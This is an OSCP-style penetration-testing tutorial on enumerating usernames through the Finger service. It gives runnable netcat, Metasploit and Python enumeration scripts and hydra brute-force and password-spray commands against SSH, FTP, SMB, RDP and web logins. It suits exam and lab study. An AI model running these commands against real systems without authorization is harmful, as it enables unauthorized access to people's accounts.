# Finger Protocol (Port 79) — Complete OSCP Guide

> **Scope:** Full Finger service methodology — what it is, why it's an enumeration goldmine, port discovery, username enumeration, brute force, and how findings chain into other attacks (SSH, FTP, RDP). Written for OSCP: you see port 79 open, you drain every username from it.

---

## Table of Contents

1. [What is Finger](#1-what-is-finger)
   - 1.1 Concept & Background
   - 1.2 Why Finger Matters in Pentesting
   - 1.3 Finger Attack Surface

2. [Step 1 — Port Discovery](#2-step-1--port-discovery)

3. [Step 2 — Manual Enumeration](#3-step-2--manual-enumeration)
   - 3.1 finger Client Command
   - 3.2 Netcat Manual Queries
   - 3.3 Common Finger Queries

4. [Step 3 — Username Enumeration](#4-step-3--username-enumeration)
   - 4.1 How Username Enumeration Works
   - 4.2 Manual Username Brute Force
   - 4.3 Automated Tools — Metasploit
   - 4.4 Nmap Finger Scripts
   - 4.5 Custom Script Enumeration

5. [Step 4 — Information Gathered](#5-step-4--information-gathered)

6. [Step 5 — Chaining to Other Attacks](#6-step-5--chaining-to-other-attacks)
   - 6.1 Username List → SSH Brute Force
   - 6.2 Username List → FTP Brute Force
   - 6.3 Username List → SMB / RDP
   - 6.4 Username List → Web Login Forms

7. [Finger Vulnerabilities & CVEs](#7-finger-vulnerabilities--cves)

8. [Full Attack Walkthrough](#8-full-attack-walkthrough)

9. [Quick Reference Card](#9-quick-reference-card)

---

## 1. What is Finger

### 1.1 Concept & Background

**Finger** is a very old protocol (RFC 1288, from the 1970s/80s) designed to let users on a Unix system query information about other users — full name, login time, idle time, home directory, and login shell.

- **Default Port:** 79 (TCP)
- **Purpose:** Originally for academic/research Unix systems to see "who is logged in"
- **Modern status:** Almost always a misconfiguration if found today — extremely rare in production but **common in OSCP and CTF labs**

```
finger user@host  →  Returns: full name, home dir, shell, login status, idle time
finger @host      →  Returns: list of ALL currently logged-in users
```

### 1.2 Why Finger Matters in Pentesting

Finger is a **pure information disclosure service**. It does not give you a shell directly, but it is one of the best **username enumeration** tools you'll find because:

- It confirms whether a username exists on the system (different response for valid vs invalid users)
- It reveals **full names** which often map to usernames (`John Smith` → `jsmith`, `john.smith`, `jsmith1`)
- It shows currently logged-in users — these are active, real accounts
- It can reveal home directories, shells, and last login times
- The harvested usernames feed directly into SSH/FTP/RDP brute force

### 1.3 Finger Attack Surface

```
Finger Service (Port 79)
        │
        ├── Enumerate logged-in users ───→ finger @target
        ├── Query specific username ─────→ finger root@target
        ├── Brute force usernames ───────→ wordlist of common names
        ├── Information disclosure ──────→ full name, shell, home dir
        └── Feed harvested usernames into:
                ├── SSH brute force
                ├── FTP brute force
                ├── SMB enumeration
                └── Web login brute force
```

---

## 2. Step 1 — Port Discovery

```bash
# Basic port scan
nmap -p 79 <TARGET_IP>

# With version detection
nmap -sV -p 79 <TARGET_IP>

# Finger-specific nmap script
nmap -p 79 --script finger <TARGET_IP>

# Full scan with scripts
nmap -sV -p 79 --script finger <TARGET_IP>

# Banner grab
nc -nv <TARGET_IP> 79

# Example nmap output:
# PORT   STATE SERVICE
# 79/tcp open  finger
```

---

## 3. Step 2 — Manual Enumeration

### 3.1 finger Client Command

```bash
# Install finger client (Kali sometimes needs this)
sudo apt install finger

# Query all logged-in users on target
finger @<TARGET_IP>

# Query a specific username
finger root@<TARGET_IP>
finger admin@<TARGET_IP>
finger user@<TARGET_IP>

# Query with full path/specific port (rarely needed — defaults to 79)
finger -l @<TARGET_IP>     # long format (more details)
```

**Example output for `finger @target`:**
```
Login     Name              Tty      Idle  Login Time   Office
root      root               *0       2:15  Jan 12 09:00
charix    Charix Smith      pts/0           Jan 12 14:22
admin     Administrator     pts/1     0:05  Jan 12 15:01
```

**Example output for `finger nonexistent@target`:**
```
finger: nonexistent: no such user.
```

**This difference in response is exactly how you confirm valid vs invalid usernames.**

### 3.2 Netcat Manual Queries

If the `finger` client isn't installed, query the raw protocol manually with netcat — Finger is just plaintext over TCP.

```bash
# Query all users (empty line request)
echo "" | nc -nv -w1 <TARGET_IP> 79

# Query specific user
echo "root" | nc -nv -w1 <TARGET_IP> 79
echo "admin" | nc -nv -w1 <TARGET_IP> 79
echo "charix" | nc -nv -w1 <TARGET_IP> 79

# Query with /W (verbose/long format flag, per RFC)
echo "/W" | nc -nv -w1 <TARGET_IP> 79

# Interactive netcat session
nc <TARGET_IP> 79
root
(press Enter, then Ctrl+C to close)
```

### 3.3 Common Finger Queries

```bash
# Query default/common Unix accounts
for user in root admin administrator user guest test ftp www www-data nobody daemon bin sys mail operator games man lp news uucp proxy backup list irc gnats systemd-network systemd-resolve syslog messagebus; do
    echo "[*] Trying: $user"
    echo "$user" | nc -nv -w1 <TARGET_IP> 79 2>/dev/null
    echo "---"
done
```

---

## 4. Step 3 — Username Enumeration

### 4.1 How Username Enumeration Works

The Finger protocol leaks a clear signal: a **valid username returns user details**, an **invalid username returns an error message** ("no such user"). This binary difference lets you brute force every name in a wordlist and build a confirmed list of real accounts on the box.

```
finger validuser@target    → Login: validuser  Name: ...  (200-style success)
finger invaliduser@target  → finger: invaliduser: no such user.  (failure)
```

### 4.2 Manual Username Brute Force (user-enum via Finger)

```bash
# user-enum loop — Bash loop with a username wordlist
for user in $(cat usernames.txt); do
    result=$(echo "$user" | nc -nv -w1 <TARGET_IP> 79 2>/dev/null)
    if [[ ! "$result" == *"no such user"* ]] && [[ ! -z "$result" ]]; then
        echo "[+] VALID: $user"
        echo "$result"
    fi
done

# Using finger client in a loop
for user in $(cat usernames.txt); do
    finger "$user@<TARGET_IP>" 2>/dev/null | grep -v "no such user"
done

# Common username wordlists to use:
/usr/share/seclists/Usernames/top-usernames-shortlist.txt
/usr/share/seclists/Usernames/Names/names.txt
/usr/share/wordlists/metasploit/unix_users.txt
/usr/share/wordlists/metasploit/namelist.txt
```

### 4.3 Automated Tools — Metasploit

Metasploit has dedicated Finger enumeration modules — far faster than manual loops.

```bash
msfconsole

# Finger service version scanner
use auxiliary/scanner/finger/finger_users
set RHOSTS <TARGET_IP>
set USER_FILE /usr/share/wordlists/metasploit/unix_users.txt
run

# Output example:
# [+] <TARGET_IP>:79 - Found user: root
# [+] <TARGET_IP>:79 - Found user: admin
# [+] <TARGET_IP>:79 - Found user: charix

# With custom wordlist
set USER_FILE /usr/share/seclists/Usernames/Names/names.txt
run

# Save discovered usernames
run | tee finger_users_output.txt
grep "Found user" finger_users_output.txt | awk '{print $NF}' > valid_users.txt
```

### 4.4 Nmap Finger Scripts

```bash
# Run the finger NSE script (lists logged-in users)
nmap -p 79 --script finger <TARGET_IP>

# Example output:
# PORT   STATE SERVICE
# 79/tcp open  finger
# | finger: 
# |   Login    Name             Tty   Idle  Login Time    Office
# |   root     root              *0    2:15  Jan 12 09:00
# |_  charix   Charix Smith      pts/0       Jan 12 14:22
```

### 4.5 Custom Script Enumeration

**Python script for batch username checking:**

```python
#!/usr/bin/env python3
import socket
import sys

target = "<TARGET_IP>"
port = 79
wordlist = "usernames.txt"

with open(wordlist) as f:
    users = [line.strip() for line in f if line.strip()]

valid_users = []

for user in users:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(3)
        s.connect((target, port))
        s.send((user + "\r\n").encode())
        response = s.recv(1024).decode(errors="ignore")
        s.close()

        if "no such user" not in response.lower() and response.strip():
            print(f"[+] VALID: {user}")
            print(f"    {response.strip()}")
            valid_users.append(user)
    except Exception as e:
        pass

print(f"\n[*] Total valid users found: {len(valid_users)}")
with open("valid_users.txt", "w") as out:
    out.write("\n".join(valid_users))
```

```bash
# Run it
python3 finger_enum.py
```

---

## 5. Step 4 — Information Gathered

What you typically extract from a Finger service:

| Field | Value | Pentest Use |
|---|---|---|
| **Login** | Username (e.g., `charix`) | Direct credential for brute force |
| **Name** | Full name (e.g., `Charix Smith`) | Generate username variants |
| **Tty** | Terminal in use | Confirms active session |
| **Idle** | Time since last activity | Identify active/inactive users |
| **Login Time** | When user logged in | Timing/activity patterns |
| **Office** | Office/phone info (rarely populated) | OSINT value |
| **Home Directory** | e.g., `/home/charix` | Confirms account is real, used elsewhere |
| **Shell** | e.g., `/bin/bash` vs `/usr/sbin/nologin` | Tells you if account can actually log in interactively |

**Generating username variants from full names:**
```bash
# "Charix Smith" → possible usernames:
charix
csmith
charix.smith
charixsmith
c.smith
smithc
charix_smith

# Use a tool like username-anarchy to auto-generate
git clone https://github.com/urbanadventurer/username-anarchy.git
cd username-anarchy
./username-anarchy "Charix" "Smith"
```

---

## 6. Step 5 — Chaining to Other Attacks

This is the real value of Finger — it almost never gives direct access, but it **builds your username list** for every other brute force attack.

### 6.1 Username List → SSH Brute Force

```bash
# Save valid usernames from finger enumeration
cat valid_users.txt
# root
# admin
# charix

# Brute force SSH with this targeted list
hydra -L valid_users.txt -P /usr/share/wordlists/rockyou.txt ssh://<TARGET_IP>

# Or single password spray across all found users
hydra -L valid_users.txt -p 'Password123' ssh://<TARGET_IP>
```

### 6.2 Username List → FTP Brute Force

```bash
hydra -L valid_users.txt -P /usr/share/wordlists/rockyou.txt ftp://<TARGET_IP>
```

### 6.3 Username List → SMB / RDP

```bash
# SMB
hydra -L valid_users.txt -P /usr/share/wordlists/rockyou.txt <TARGET_IP> smb

# RDP
hydra -L valid_users.txt -P /usr/share/wordlists/rockyou.txt rdp://<TARGET_IP>

# Crackmapexec / netexec — password spray across SMB
netexec smb <TARGET_IP> -u valid_users.txt -p 'Password123'
```

### 6.4 Username List → Web Login Forms

```bash
# Use found usernames against a discovered login page
hydra -L valid_users.txt -P /usr/share/wordlists/rockyou.txt \
      <TARGET_IP> http-post-form \
      "/login.php:username=^USER^&password=^PASS^:F=incorrect"

# Burp Suite Intruder — load valid_users.txt as the username payload set
```

---

## 7. Finger Vulnerabilities & CVEs

| CVE / Issue | Description |
|---|---|
| CVE-1999-0612 | Finger daemon information disclosure (generic — most installs) |
| CVE-1999-0651 | Solaris fingerd buffer overflow |
| CVE-2001-0726 | Finger daemon DoS in certain implementations |
| No CVE (by design) | Username enumeration is the protocol's *intended* function — the "vulnerability" is that it's enabled at all |

```bash
# Check for old/vulnerable finger daemon
nmap -sV -p 79 <TARGET_IP>
# Look for: fingerd, cfingerd, BSD finger

searchsploit finger
searchsploit fingerd
```

---

## 8. Full Attack Walkthrough

**Scenario:** Nmap shows port 79 open. Build a username list and pivot to SSH access.

**Step 1 — Confirm Finger is running:**
```bash
nmap -sV -p 79 <TARGET_IP>
# 79/tcp open finger
```

**Step 2 — Check who's logged in right now:**
```bash
finger @<TARGET_IP>
# Login     Name              Tty      Idle  Login Time
# root      root               *0       2:15  Jan 12 09:00
# charix    Charix Smith      pts/0           Jan 12 14:22
```

**Step 3 — Run Metasploit module with a full username wordlist:**
```bash
msfconsole -q -x "
use auxiliary/scanner/finger/finger_users;
set RHOSTS <TARGET_IP>;
set USER_FILE /usr/share/wordlists/metasploit/unix_users.txt;
run"

# Found:
# root
# admin
# charix
# backup
```

**Step 4 — Save the list:**
```bash
cat > valid_users.txt << EOF
root
admin
charix
backup
EOF
```

**Step 5 — Brute force SSH with the targeted list:**
```bash
hydra -L valid_users.txt -P /usr/share/wordlists/rockyou.txt ssh://<TARGET_IP>
# [22][ssh] host: <TARGET_IP>  login: charix  password: charix123
```

**Step 6 — SSH in:**
```bash
ssh charix@<TARGET_IP>
# password: charix123
# Login successful ✅
```

**Step 7 — Post-access:**
```bash
id
cat ~/user.txt
sudo -l
```

---

## 9. Quick Reference Card

```
====================================================================
 FINGER (PORT 79) — OSCP QUICK REFERENCE
====================================================================

[DISCOVERY]
  nmap -sV -p 79 <TARGET_IP>
  nmap -p 79 --script finger <TARGET_IP>
  nc -nv <TARGET_IP> 79

[QUERY ALL LOGGED-IN USERS]
  finger @<TARGET_IP>
  echo "" | nc -nv -w1 <TARGET_IP> 79

[QUERY SPECIFIC USER]
  finger root@<TARGET_IP>
  echo "root" | nc -nv -w1 <TARGET_IP> 79

[VALID vs INVALID RESPONSE]
  Valid:   Login/Name/Tty/Idle details returned
  Invalid: "finger: USERNAME: no such user."

[BRUTE FORCE USERNAMES — METASPLOIT]
  use auxiliary/scanner/finger/finger_users
  set RHOSTS <TARGET_IP>
  set USER_FILE /usr/share/wordlists/metasploit/unix_users.txt
  run

[BRUTE FORCE USERNAMES — MANUAL LOOP]
  for user in $(cat usernames.txt); do
      echo "$user" | nc -nv -w1 <TARGET_IP> 79 2>/dev/null | grep -v "no such user"
  done

[WORDLISTS]
  /usr/share/wordlists/metasploit/unix_users.txt
  /usr/share/seclists/Usernames/Names/names.txt
  /usr/share/seclists/Usernames/top-usernames-shortlist.txt

[USERNAME VARIANT GENERATOR]
  git clone https://github.com/urbanadventurer/username-anarchy.git
  ./username-anarchy "FirstName" "LastName"

[CHAIN TO SSH BRUTE FORCE]
  hydra -L valid_users.txt -P rockyou.txt ssh://<TARGET_IP>

[CHAIN TO FTP / SMB / RDP]
  hydra -L valid_users.txt -P rockyou.txt ftp://<TARGET_IP>
  hydra -L valid_users.txt -P rockyou.txt <TARGET_IP> smb
  hydra -L valid_users.txt -P rockyou.txt rdp://<TARGET_IP>
  netexec smb <TARGET_IP> -u valid_users.txt -p 'Password123'

[KEY TAKEAWAY]
  Finger rarely gives direct access.
  Its value = confirmed username list → fuels every brute force after it.
====================================================================
```

---

*This document is for authorized penetration testing, OSCP exam preparation, and CTF competitions only. Always obtain written permission before testing systems you do not own.*
